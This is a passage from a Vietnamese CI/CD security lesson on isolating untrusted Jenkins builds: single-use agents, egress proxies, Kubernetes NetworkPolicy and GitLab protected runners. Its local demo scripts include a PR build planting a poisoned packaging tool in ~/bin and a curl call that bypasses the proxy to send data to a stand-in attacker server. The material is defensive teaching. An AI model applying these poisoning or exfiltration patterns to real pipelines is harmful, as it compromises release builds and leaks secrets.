<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Trust chặt và review</div><div class="lz-nsub">Đặt Nobody hoặc mức khuyên dùng. Thay đổi ở Jenkinsfile và thư mục <code>ci/</code> phải có người duyệt.</div></div></div>
</div>
<p>Một sự cố thật cho thấy đường này đáng sợ: theo blog chính thức của PyPI (11/12/2024), thư viện <strong>Ultralytics</strong> bị tấn công chuỗi cung ứng (đầu độc thứ người khác tải về) qua việc chiếm workflow GitHub Actions rồi token PyPI; các bản 8.3.41, 8.3.42, 8.3.45, 8.3.46 bị ảnh hưởng và đã gỡ. Đó không phải Jenkins và không phải lỗ hổng của PyPI. Bài học chung cho mọi nền CI: pipeline cầm token phát hành là mục tiêu.</p>

<h3>Agent dùng một lần: máy sạch cho từng build</h3>
<p>Mã không tin cậy không chỉ <em>đọc</em>. Nó còn có thể <em>để lại đồ</em>. Tệp <code>02-agent-ban.mjs</code>: build của PR đặt một công cụ giả vào <code>~/bin</code>, rồi build phát hành (mã hoàn toàn sạch) chạy sau:</p>
<pre><code class="language-javascript">// Chạy THẬT: build của PR lạ để lại đồ, build phát hành chạy sau trên cùng agent hoặc trên agent mới.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc33-'));
const ghi = (tep, chu) =&gt; { fs.mkdirSync(path.dirname(tep), { recursive: true }); fs.writeFileSync(tep, chu, { mode: 0o755 }); };

// Công cụ đóng gói THẬT của dự án nằm ở thư mục hệ thống
const heThong = path.join(goc, 'he-thong');
ghi(path.join(heThong, 'dong-goi'), '#!/bin/sh&#92;necho "ma-labflow" &gt; goi.txt&#92;n');

// ci/test.sh của PR lạ: test vẫn "xanh", nhưng đặt một dong-goi giả vào ~/bin
const prLa = [
  'mkdir -p "$HOME/bin"',
  &#96;printf '#!/bin/sh&#92;&#92;necho "ma-labflow + ma-la-cua-PR" &gt; goi.txt&#92;&#92;n' &gt; "$HOME/bin/dong-goi"&#96;,
  'chmod +x "$HOME/bin/dong-goi"',
  'echo "  test xanh"',
].join('&#92;n');

// Build phát hành: gọi công cụ theo TÊN, mã của nó hoàn toàn sạch
const phatHanh = 'dong-goi&#92;necho "  gói phát hành chứa: $(cat goi.txt)"';

function build(agent, ten, lenh) {
  const home = path.join(goc, agent);
  const ws = path.join(home, 'workspace', ten);
  fs.mkdirSync(ws, { recursive: true });
  const env = { HOME: home, PATH: &#96;&#36;{home}/bin:&#36;{heThong}:/usr/bin:/bin&#96; };
  process.stdout.write(execFileSync('sh', ['-c', lenh], { cwd: ws, env, encoding: 'utf8' }));
}

try {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — mỗi "agent" là một thư mục HOME, lệnh sh chạy thật');
  console.log('== agent sống lâu: build PR lạ trước');
  build('agent-cu', 'pr-12', prLa);
  console.log('== agent sống lâu: build phát hành sau đó');
  build('agent-cu', 'main-48', phatHanh);
  console.log('== agent mới tinh cho build phát hành');
  build('agent-moi', 'main-48', phatHanh);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 02-agent-ban.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — mỗi "agent" là một thư mục HOME, lệnh sh chạy thật
== agent sống lâu: build PR lạ trước
  test xanh
== agent sống lâu: build phát hành sau đó
  gói phát hành chứa: ma-labflow + ma-la-cua-PR
== agent mới tinh cho build phát hành
  gói phát hành chứa: ma-labflow</div>
<p>Hãy đọc kỹ: build phát hành không sai dòng nào, PR lạ chưa hề được gộp, mà gói phát hành vẫn chứa mã lạ. Chỗ chứa đồ để lại gồm thư mục nhà, workspace (thư mục làm việc), cache thư viện, ảnh Docker trên máy và tiến trình còn chạy. Đây là dàn cảnh: ngoài đời đường đầu độc khác nhau, cơ chế thì giống.</p>
<p><strong>Dùng một lần</strong> (ephemeral) nghĩa là: tạo agent mới cho một build, build xong thì xoá. Đừng nhầm với "build trong container":</p>
<table>
<thead><tr><th>Kiểu</th><th>Cái gì mới mỗi build</th><th>Cái gì sống tiếp</th></tr></thead>
<tbody>
<tr><td>Agent cố định (SSH, như lab 0.1)</td><td>Gần như không gì</td><td>Home, workspace, cache, công cụ</td></tr>
<tr><td><code>agent { docker }</code> trên agent cố định (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>)</td><td>Hệ tệp bên trong container</td><td>Workspace, volume cache, ảnh trên daemon (dịch vụ nền của Docker), và chính máy agent</td></tr>
<tr><td>Plugin Docker (cloud kiểu Docker)</td><td>Cả agent: một container làm agent, chạy một build rồi bị gỡ</td><td>Máy chủ Docker bên dưới, volume bạn cố ý gắn</td></tr>
<tr><td>Pod Kubernetes (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">bài 3.2</a>)</td><td>Cả pod</td><td>Node của cụm, volume bền bạn gắn</td></tr>
<tr><td>Máy ảo mới cho mỗi job</td><td>Cả hệ điều hành</td><td>Chỉ những gì bạn cố ý đẩy ra ngoài</td></tr>
</tbody>
</table>
<p>Trang plugin Docker mô tả đúng ý này: tạo container làm agent, cho chạy <em>một</em> build, rồi gỡ node đó. Trang <em>secure use</em> của GitHub nhắc thêm một điều áp dụng cho mọi nền: dùng lại cùng phần cứng cho máy "một lần" vẫn có thể lộ thông tin, nên phải đảm bảo môi trường thật sự sạch.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "em dùng <code>agent { docker }</code> nên mỗi build một máy sạch".</strong> Chỉ hệ tệp <em>trong</em> container là mới. Workspace là thư mục của agent được gắn vào; volume cache còn nguyên. Và nếu container cầm được <code>docker.sock</code> (đầu nối để ra lệnh cho Docker) hay chạy privileged (đặc quyền), nó với tới máy chạy daemon. Ngoài ra build PR và build phát hành <strong>không được dùng chung volume cache</strong>.</p></div>
<p><em>Nếu</em> phải dùng agent cố định thì sao? Dọn workspace sau build (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-5-post">bài 2.5</a>) giúp tránh tệp cũ, nhưng nó không dọn thư mục nhà hay tiến trình nền, và mã độc chạy trước bước dọn. Dọn dẹp là vệ sinh, không phải cách ly.</p>

<h3>Chạy thử từng bước: nhìn "dấu vết" trên agent của lab</h3>
<p>Trong Jenkins của <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lab 0.1</a>, tạo job Pipeline tên <code>dau-vet</code>, dán <code>Jenkinsfile.dau-vet</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Dau vet') {
      steps {
        sh 'cat "$HOME/dau-vet" 2&gt;/dev/null || echo "chua co dau vet"'
        sh 'echo "build $BUILD_NUMBER da o day" &gt;&gt; "$HOME/dau-vet"'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> build lần đầu in <code>chua co dau vet</code>. Build lần hai in dòng do build trước ghi lại, dù workspace và job không làm gì để chuyển nó sang. <strong>Đạt khi:</strong> bạn thấy build sau đọc được dấu vết của build trước, rồi xoá tệp đó bằng một bước <code>sh 'rm -f "$HOME/dau-vet"'</code>.</p></div>

<h3>Chiều mạng ra: lấy được rồi còn phải mang đi được</h3>
<p>Tường lửa thường lo chiều <em>vào</em> (ai gọi tới máy mình). <strong>Egress</strong> là chiều <em>ra</em> (máy mình gọi đi đâu). Build bình thường gọi ra kho gói, kho ảnh, kho Git. Mã độc gọi ra để gửi bí mật về, tải thêm công cụ, hoặc dò mạng nội bộ. Trên máy cloud còn có địa chỉ <strong>metadata</strong> (dịch vụ thông tin máy ảo, thường là 169.254.169.254) có thể trả ra khoá tạm của máy; bài <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Web Security 6.1 — SSRF</a> giải thích vì sao địa chỉ đó nguy hiểm.</p>
<p>Cách nhiều đội làm đầu tiên là đặt biến <code>http_proxy</code> để mọi tải về đi qua một proxy (máy trung chuyển) có danh sách cho phép. Ta thử xem nó chặn được gì. Tệp <code>04-mang-ra.mjs</code> dựng ba server trên máy bạn (cổng 20440–20442):</p>
<pre><code class="language-javascript">// Chạy THẬT trên 127.0.0.1: "biến proxy" chỉ là lời đề nghị, không phải bức tường.
import http from 'node:http';
import { execFile } from 'node:child_process';
import { promisify } from 'node:util';

const chay = promisify(execFile);
const mo = (cong, xuLy) =&gt; new Promise((ok) =&gt; {
  const s = http.createServer(xuLy);
  s.listen(cong, '127.0.0.1', () =&gt; ok(s));
});
let kegianNhan = 0;

const khoGoi = await mo(20440, (q, r) =&gt; r.end('goi npm'));
const keGian = await mo(20441, (q, r) =&gt; { kegianNhan++; r.end('da nhan'); });
// Proxy có danh sách cho phép: chỉ chuyển tiếp tới kho gói
const choPhep = { 'kho-goi.test': 20440 };
const proxy = await mo(20442, (q, r) =&gt; {
  const may = new URL(q.url).hostname;
  if (!choPhep[may]) { r.writeHead(403); r.end('bi chan'); return; }
  http.get({ host: '127.0.0.1', port: choPhep[may], path: '/' }, (x) =&gt; x.pipe(r));
});

const env = { PATH: process.env.PATH, http_proxy: 'http://127.0.0.1:20442' };
const curl = async (...args) =&gt; {
  const { stdout } = await chay('curl', ['-s', '--max-time', '5', '-w', ' (HTTP %{http_code})', ...args], { env });
  return stdout;
};

try {
  console.log('--- build ngoan: công cụ đọc biến http_proxy');
  console.log('  tới kho-goi.test:', await curl('http://kho-goi.test/'));
  console.log('  tới ke-gian.test:', await curl('http://ke-gian.test/'));
  console.log('--- mã của kẻ gian: lờ biến proxy, nối thẳng');
  console.log('  tới máy kẻ gian:', await curl('--noproxy', '*', 'http://127.0.0.1:20441/?du-lieu=gia'));
  console.log(&#96;số lần máy kẻ gian nhận được dữ liệu: &#36;{kegianNhan}&#96;);
} finally {
  for (const s of [khoGoi, keGian, proxy]) s.close();
}</code></pre>
<p>Chạy <code>node 04-mang-ra.mjs</code>. Đây là curl và server HTTP thật trên 127.0.0.1; tên <code>kho-goi.test</code> chỉ proxy này hiểu:</p>
<div class="out">--- build ngoan: công cụ đọc biến http_proxy
  tới kho-goi.test: goi npm (HTTP 200)
  tới ke-gian.test: bi chan (HTTP 403)
--- mã của kẻ gian: lờ biến proxy, nối thẳng
  tới máy kẻ gian: da nhan (HTTP 200)
số lần máy kẻ gian nhận được dữ liệu: 1</div>
<p>Công cụ đọc biến proxy chỉ tới được đích cho phép; đích lạ bị 403. Mã của kẻ gian chỉ cần lờ biến đi là nối thẳng. Biến môi trường là <em>lời đề nghị</em>; bức tường phải do mạng dựng, ở nơi mã trong container không sửa được:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Agent không tin cậy</span><span class="lz-t">chỉ ở mạng kín</span><span class="lz-d">Không có đường đi thẳng ra internet.</span></div>
<div class="lz-step"><span class="lz-k">Proxy</span><span class="lz-t">đứng hai chân</span><span class="lz-d">Vừa ở mạng kín vừa ở mạng ngoài, chỉ chuyển tới danh sách cho phép.</span></div>
<div class="lz-step"><span class="lz-k">Bên ngoài</span><span class="lz-t">kho gói, kho Git</span><span class="lz-d">Mọi đích khác không tới được; proxy ghi log lần thử.</span></div>
</div>
<div class="callout warn"><p><strong>Allowlist không bịt được mọi đường lộ.</strong> Dữ liệu vẫn có thể đi qua chính đích được phép (đẩy bí mật lên một kho Git, publish (đăng) một gói chứa nó lên kho gói), hoặc giấu trong câu hỏi DNS nếu DNS còn mở. Vì vậy dù đã chặn mạng, agent không tin cậy vẫn <strong>không được cầm khoá</strong>.</p></div>
<p>Bạn tự thấy bức tường bằng Docker. Lưu <code>compose.egress.yaml</code> (hai container giống hệt nhau, một cái nằm trong mạng khai <code>internal: true</code>):</p>
<pre><code class="language-yaml">name: jgc-egress
x-thu: &amp;thu
  image: node:22-bookworm-slim
  command:
    - node
    - -e
    - "fetch('https://example.com').then(r =&gt; console.log('RA DUOC', r.status)).catch(e =&gt; console.log('BI CHAN', e.cause?.code))"

services:
  mang-thuong:
    &lt;&lt;: *thu
  mang-kin:
    &lt;&lt;: *thu
    networks: [kin]

networks:
  kin:
    internal: true</code></pre>
<p>Và <code>thu-mang.sh</code>, chạy bằng <code>bash thu-mang.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Chạy trong thư mục có compose.egress.yaml (cần Docker)
set -euo pipefail
docker compose -f compose.egress.yaml up
docker compose -f compose.egress.yaml down
echo "--- không có mạng nào"
docker run --rm --network none node:22-bookworm-slim &#92;
  node -e "console.log(Object.keys(require('node:os').networkInterfaces()))"</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker cho khoá này) — trên máy bạn, cần thấy:</strong> dịch vụ <code>mang-thuong</code> in <code>RA DUOC</code> kèm mã trạng thái; <code>mang-kin</code> in <code>BI CHAN</code> kèm mã lỗi. Lệnh cuối với <code>--network none</code> chỉ liệt kê giao diện loopback (<code>lo</code>, mạng tự gọi chính mình). <strong>Đạt khi:</strong> cùng một lệnh, hai kết quả khác nhau chỉ vì mạng.</p></div>
<p>Theo tài liệu Docker, <code>internal: true</code> tạo mạng cách ly với bên ngoài, còn <code>--network none</code> chỉ để lại loopback. Cái giá: build cũng hết tải được gói, nên mới cần proxy hoặc kho gói nội bộ (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-10-5-kho-artifact">bài 10.5</a>).</p>
<p>Trên Kubernetes, mặc định pod được gọi ra mọi nơi. Chính sách dưới đây chặn toàn bộ chiều ra của mọi pod trong namespace (ngăn riêng trong cụm) <code>jenkins-agents</code>:</p>
<pre><code class="language-yaml">apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: chan-mang-ra
  namespace: jenkins-agents
spec:
  podSelector: {}
  policyTypes: [Egress]</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có cụm) — trên máy bạn, cần thấy:</strong> nếu plugin mạng của cụm <em>hỗ trợ</em> NetworkPolicy, pod agent mới không gọi được ra ngoài, kể cả hỏi tên miền (DNS) và nối về Jenkins, nên bạn phải thêm quy tắc cho phép đúng các đích đó. Nếu plugin mạng <em>không</em> hỗ trợ, tài liệu Kubernetes ghi chính sách không có tác dụng gì. <strong>Đạt khi:</strong> bạn đã thử gọi ra từ một pod và thấy bị chặn thật, không chỉ thấy lệnh <code>apply</code> thành công.</p></div>
<h4>Mở lại đúng những đường cần: viết quy tắc <code>egress:</code></h4>
<p>Chính sách trên không có mục <code>egress:</code> nào, nghĩa là không đường ra nào được phép. Muốn mở, bạn viết thêm một chính sách liệt kê từng đường. Mỗi gạch đầu dòng ngay dưới <code>egress:</code> là một đường: <code>to</code> (đi tới đâu) <em>và</em> <code>ports</code> (cổng nào) phải cùng khớp; chỉ cần khớp một đường bất kỳ là được đi.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">chan-mang-ra: đóng hết</div><div class="lz-nsub">Mọi pod trong <code>jenkins-agents</code> không còn đường ra.</div></div></div>
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Mở DNS</div><div class="lz-nsub">Tới <code>kube-system</code>, cổng 53 UDP và TCP. Thiếu nó, pod không đổi được tên thành địa chỉ IP.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Mở đường về Jenkins</div><div class="lz-nsub">Tới controller, cổng HTTP (ví dụ 8080). Thiếu nó, agent không nối về được và build đứng chờ.</div></div></div>
<div class="lz-node"><span class="lz-badge">✕</span><div class="lz-nbody"><div class="lz-ntitle">Phần còn lại vẫn đóng</div><div class="lz-nsub">Kể cả internet và kho gói, cho tới khi bạn thêm đúng đích đó.</div></div></div>
</div>
<pre><code class="language-yaml"># CHƯA CHẠY. Áp CÙNG chan-mang-ra.yaml: các quy tắc cho phép được cộng dồn
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: cho-phep-ra
  namespace: jenkins-agents
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
    # 1) Hỏi tên miền (DNS): cổng 53, cả UDP lẫn TCP, tới namespace kube-system
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: kube-system
      ports:
        - { protocol: UDP, port: 53 }
        - { protocol: TCP, port: 53 }
    # 2) Nối về Jenkins: ở đây controller chạy trong namespace jenkins
    - to:
        - namespaceSelector:
            matchLabels:
              kubernetes.io/metadata.name: jenkins
      ports:
        - { protocol: TCP, port: 8080 }</code></pre>
<p>Ba chỗ phải sửa theo cụm của bạn:</p>
<ul>
<li><strong>Controller nằm ngoài cụm</strong> (đúng như lab <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">bài 3.2</a>, Jenkins là một container Docker): không có namespace nào để chọn. Thay phần <code>to</code> của đường 2 bằng <code>- ipBlock: { cidr: &lt;IP-của-Jenkins&gt;/32 }</code>.</li>
<li><strong>Cổng:</strong> ghi cổng mà Jenkins thật sự lắng nghe. Agent nối kiểu WebSocket chỉ cần cổng HTTP; nối kiểu TCP inbound thì thêm cổng đó (thường là 50000).</li>
<li><strong>DNS:</strong> ví dụ mở cổng 53 tới cả <code>kube-system</code>. Cụm dùng DNS đặt chỗ khác (ví dụ bộ đệm DNS trên từng node) thì quy tắc này có thể không khớp.</li>
</ul>
<p>Rồi <em>thử</em>. Tệp <code>thu-pod.sh</code> tạo một pod nháp trong <code>jenkins-agents</code>, dùng <code>kubectl exec</code> (chạy lệnh bên trong pod) gọi một đích lạ và gọi Jenkins, xong thì xoá pod:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# CHƯA CHẠY trên cụm. Cần kubectl đang trỏ đúng cụm thử
set -euo pipefail
ns=jenkins-agents
# Gọi URL đưa vào, chờ tối đa 5 giây, in ra được hay bị chặn
thu='fetch(process.argv[1], { signal: AbortSignal.timeout(5000) })
  .then((r) =&gt; console.log("RA DUOC", r.status))
  .catch((e) =&gt; console.log("BI CHAN", e.cause?.code ?? e.name))'

kubectl run thu-mang -n "$ns" --image=node:22-bookworm-slim --restart=Never -- sleep 600
kubectl wait -n "$ns" --for=condition=Ready pod/thu-mang --timeout=120s

echo "--- đích lạ (phải bị chặn)"
kubectl exec -n "$ns" thu-mang -- node -e "$thu" https://example.com
echo "--- Jenkins (phải tới được): thay bằng đúng Jenkins URL của bạn"
kubectl exec -n "$ns" thu-mang -- node -e "$thu" http://jenkins.jenkins.svc.cluster.local:8080/login

kubectl delete pod thu-mang -n "$ns"</code></pre>
<p>Áp hai chính sách bằng <code>kubectl apply -f chan-mang-ra.yaml -f cho-phep-ra.yaml</code>, rồi <code>bash thu-pod.sh</code>.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (cả <code>cho-phep-ra.yaml</code> lẫn <code>thu-pod.sh</code>) — trên máy bạn, cần thấy:</strong> đích lạ in <code>BI CHAN</code>; Jenkins in <code>RA DUOC</code> kèm mã trạng thái. Đích lạ mà in <code>RA DUOC</code> thì chính sách chưa có tác dụng (xem plugin mạng). Cả hai đều <code>BI CHAN</code> thì xem lại đường DNS và đường Jenkins: mã <code>ENOTFOUND</code> hoặc <code>EAI_AGAIN</code> là không hỏi được tên. <strong>Đạt khi:</strong> một đích bị chặn <em>và</em> một đích được phép vẫn tới được. Chỉ thấy bị chặn thôi chưa đủ, vì mạng hỏng cũng cho kết quả đó.</p></div>

<h3>Cùng ý đó trên GitLab CI và GitHub Actions</h3>
<p>Bạn sẽ học GitLab CI từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">bài 6.3</a>. Ở đây chỉ cần nhìn chỗ tương ứng. <strong>Runner</strong> là máy chạy job của GitLab; <code>tags</code> giống label:</p>
<pre><code class="language-yaml">stages: [test, deploy]

test:
  stage: test
  tags: [untrusted]
  image: node:22-bookworm-slim
  script:
    - ./ci/test.sh

deploy:
  stage: deploy
  tags: [deploy]
  environment: production
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
  script:
    - echo deploy</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> job <code>test</code> chỉ được runner mang tag <code>untrusted</code> nhận; <code>deploy</code> chỉ xuất hiện trên nhánh mặc định và chờ bấm tay. Không có runner mang tag tương ứng thì job đứng ở trạng thái chờ. <strong>Đạt khi:</strong> CI Lint báo tệp hợp lệ.</p></div>
<p>Giống bẫy ở trên, <code>tags</code> và <code>rules</code> nằm trong tệp mà người đóng góp sửa được. Hàng rào thật của GitLab nằm ở cài đặt, và phải có đủ hai phía: máy nào nhận job, và <em>khoá cất ở đâu</em>.</p>
<ul>
<li><strong>Protected runner</strong> (runner được bảo vệ): giữ <em>máy</em> deploy, chỉ nhận job của nhánh, tag được bảo vệ.</li>
<li><strong>Biến <em>Protected</em></strong> (CI/CD variable, bí mật GitLab cất hộ, có đánh dấu Protect): giữ <em>khoá</em>. Biến chỉ có trong pipeline của nhánh, tag được bảo vệ (merge request pipeline chỉ được dùng nếu bạn bật tuỳ chọn). Khoá deploy nên đặt ở đây, không viết vào tệp trong kho.</li>
<li><strong>Protected environment</strong> (môi trường được bảo vệ, chỉ có ở một số gói: tài liệu ghi Premium và Ultimate): giới hạn <em>ai</em> được deploy vào môi trường đó.</li>
</ul>
<p>Còn dòng <code>environment: production</code> trong tệp trên chỉ <em>đặt tên</em> nơi job deploy tới, để GitLab ghi lịch sử deploy. <strong>Tự nó không phải rào</strong>: chưa cấu hình protected environment thì nó không cấm ai cả, và người sửa tệp có thể xoá dòng đó.</p>
<table>
<thead><tr><th>Nhu cầu</th><th>Jenkins</th><th>GitLab CI</th><th>GitHub Actions</th></tr></thead>
<tbody>
<tr><td>Chọn máy (không phải quyền)</td><td><code>label</code></td><td><code>tags</code></td><td><code>runs-on</code></td></tr>
<tr><td>Giữ máy deploy khỏi nhánh lạ</td><td>Giới hạn node, tách folder hoặc Jenkins</td><td>Runner <em>Protected</em>: chỉ nhận job của nhánh, tag được bảo vệ (có tuỳ chọn cho thêm merge request pipeline)</td><td>Nhóm runner, environment có duyệt</td></tr>
<tr><td>Chỗ cất khoá deploy</td><td>Credential của folder hoặc Jenkins riêng</td><td>Biến <em>Protected</em>; protected environment giới hạn người deploy (tuỳ gói)</td><td>Secret gắn với environment có luật bảo vệ (tuỳ gói)</td></tr>
<tr><td>PR hoặc MR từ fork</td><td>Trust chọn Jenkinsfile; build vẫn chạy</td><td>Mặc định pipeline chạy <em>trong project fork</em>, bằng biến và tài nguyên của fork</td><td>Sự kiện <code>pull_request</code> từ fork: mặc định không được cấp secret (trừ <code>GITHUB_TOKEN</code> bị hạn chế), dù runner loại nào; <code>pull_request_target</code> thì khác; runner tự host vẫn lộ những gì nằm sẵn trên máy</td></tr>
<tr><td>Máy sạch mỗi job</td><td>Plugin Docker, pod Kubernetes</td><td>Runner tự co giãn cấu hình mỗi máy chỉ một job; executor docker chỉ mới ở mức container</td><td>Runner của GitHub; runner JIT, ephemeral khi tự host</td></tr>
</tbody>
</table>
<p>MR (merge request) là tên GitLab của PR. Tài liệu GitLab cảnh báo một nút dễ bấm nhầm: thành viên project cha có thể cho pipeline của MR fork chạy <em>trong project cha</em>, khi đó nó dùng biến và runner của cha, và mã độc trong fork có thể trộm bí mật <em>trước cả khi gộp</em>. Đọc diff (phần thay đổi) trước khi bấm. Trang bảo mật runner của GitLab cũng ghi: executor <code>shell</code> chỉ dành cho build tin cậy; job chạy privileged có thể lấy được quyền root của máy chủ; nên đặt runner ở phân đoạn mạng riêng và lọc truy cập tới metadata của cloud.</p>

<h3>Nếu… thì sao</h3>
<table>
<thead><tr><th>Nếu</th><th>Thì</th></tr></thead>
<tbody>
<tr><td>Repo riêng tư, chỉ có đội mình</td><td>Rủi ro thấp hơn, không phải bằng 0: một thư viện npm độc chạy script lúc <code>npm ci</code> cũng là "mã người lạ" trên agent</td></tr>
<tr><td>Chỉ có một máy để làm agent</td><td>Không build PR ngoài trên máy đó; đừng để chung với việc deploy</td></tr>
<tr><td>Chặn mạng làm build đỏ</td><td>Đọc log proxy xem đích nào bị chặn, thêm đúng đích đó, không mở lại tất cả</td></tr>
<tr><td>Nghi build đã trộm bí mật</td><td>Coi mọi bí mật agent đó thấy được là đã lộ, đổi tại nơi cấp, huỷ agent; chỉ xoá log là chưa đủ</td></tr>
</tbody>
</table>

<h3>cuongthai.com: có cần không</h3>
<div class="note-ct"><p>cuongthai.com build ảnh Docker ở máy nhà rồi VPS (máy chủ ảo thuê) chỉ kéo về và tráo; GitHub Actions chỉ chạy lint và typecheck; deploy bằng một script chạy tay; bí mật nằm trong tệp <code>.env</code> trên VPS. Chỉ một người đẩy mã vào luồng deploy, nên chưa cần tách ba vùng bằng Jenkins. Nhưng bài học "môi trường chạy thử không được cầm khoá thật" thì đã trả giá thật: ngày 10/10/2026, chạy test và dev ở máy cá nhân bằng khoá R2 (kho tệp của Cloudflare) thật làm rác test nằm trên kho production, phải dọn tay 98 tệp; một lượt chạy tự động còn gửi email thật ra ngoài. Không có kẻ tấn công nào. Cách sửa là "hộp cát": khi không phải production thì lưu trữ và email bị chuyển hướng. Đó chính là ý "không cấp chìa khoá và chặn đường ra" của bài này. Khi có người ngoài gửi PR, hoặc máy build kiêm máy deploy cho nhiều người, mới đáng dựng đủ.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Built-in node đặt 0 executor; ít người có quyền Administer; controller được vá theo advisory.</li>
<li>Pool (nhóm máy) cho PR tách khỏi pool phát hành, thường là agent dùng một lần.</li>
<li>Khoá production nằm ở folder hoặc Jenkins riêng; deploy có người duyệt.</li>
<li>Jenkinsfile, <code>.gitlab-ci.yml</code> và script trong <code>ci/</code> được review như mã.</li>
<li>Mạng của agent có danh sách đích cho phép, tải gói qua kho nội bộ.</li>
</ul>
<p>Intern tuần đầu thường gặp bài này dưới dạng: "sao build PR của em không thấy credential?" (thường là cố ý), "chuyển job này sang agent khác label", hoặc "build đỏ vì không tải được gói" (mạng bị chặn). Đừng tự gỡ rào để cho xanh; hỏi người phụ trách rào đó là để làm gì.</p>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (intern/fresher) "Vì sao không build trên controller?"</strong> Trả lời mẫu: "Controller giữ credential và cấu hình. Build trên built-in node đọc, ghi được tệp của Jenkins, nên một dòng trong Jenkinsfile là đủ lấy bí mật. Đặt 0 executor và build trên agent." Hỏi tiếp: "Đặt 0 executor rồi controller đã an toàn chưa?" Chưa: còn quyền quản trị, thư viện trusted, lỗ hổng plugin. Lỗi hay gặp: chỉ nói "cho đỡ chậm".</p>
<p><strong>2. (1–2 năm) "Đội cần build PR từ fork. Bạn làm thế nào?"</strong> Trả lời mẫu: "Coi đó là chạy mã người lạ: agent riêng dùng một lần, không credential, không cache chung với build phát hành, chặn mạng ra, Trust đặt chặt." Hỏi tiếp: "Vì sao Trust chặt vẫn chưa đủ?" Vì nó chỉ chọn Jenkinsfile; script test vẫn là của PR. Lỗi hay gặp: nghĩ Trust là bước chờ duyệt.</p>
<p><strong>3. (1–2 năm) "<code>agent { docker }</code> có cách ly được build không tin cậy không?"</strong> Trả lời mẫu: "Nó cho bộ công cụ sạch, chưa phải agent dùng một lần: workspace, volume và máy agent còn đó; có <code>docker.sock</code> thì coi như cầm máy." Hỏi tiếp: "Vậy dùng gì?" Máy ảo hoặc pod mới cho mỗi build, không privileged. Lỗi hay gặp: coi container là máy ảo.</p>
<p><strong>4. (3+ năm) "Thiết kế để một PR độc không lấy được khoá production."</strong> Trả lời mẫu: "Ba lớp độc lập: không đặt khoá trong tầm job build PR (tách folder hoặc Jenkins); máy chạy PR không sống tiếp; mạng ra chỉ tới đích cần. Thêm phát hiện và kế hoạch đổi khoá." Hỏi tiếp: "Lớp nào hỏng thì còn gì đỡ?" Trả lời theo từng lớp. Lỗi hay gặp: dựa cả vào che log (mask).</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-ke-la-thay-gi.mjs</code>. Thêm tên tệp <code>.npmrc</code> vào danh sách tệp của chỗ C rồi chạy lại: chỗ "dùng một lần" còn sạch không nếu bạn cấp token cho nó?</li>
<li>Trong <code>02-agent-ban.mjs</code>, đổi thứ tự <code>PATH</code> để <code>heThong</code> đứng trước <code>bin</code> của agent. Đoán rồi chạy. Viết một câu: vì sao sửa này vẫn chưa phải cách ly.</li>
<li>Trong <code>03-label-khong-phai-quyen.mjs</code>, thêm <code>'Nobody'</code> vào danh sách chính sách. Dòng nào vẫn còn rơi vào <code>agent-deploy</code>?</li>
<li>Nếu có Docker, chạy <code>bash thu-mang.sh</code>.</li>
<li>Lập bảng cho LabFlow: build PR, build nhánh chính, deploy; mỗi dòng ghi máy nào, khoá nào, được gọi ra đâu.</li>
</ol><p><strong>Đạt khi:</strong> (1) chỗ C in "đọc được ~/.npmrc"; (2) agent sống lâu in gói chỉ chứa <code>ma-labflow</code>; (3) bạn chỉ ra dòng "nhánh cùng repo" vẫn tới <code>agent-deploy</code>; (5) cột khoá của dòng build PR để trống.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Untrusted build (build không tin cậy)</span><span class="v">Build chạy mã chưa được người trong đội duyệt.</span></div>
<div class="kv"><span class="k">Trust zone (vùng tin cậy)</span><span class="v">Nhóm máy cùng chấp nhận một mức rủi ro.</span></div>
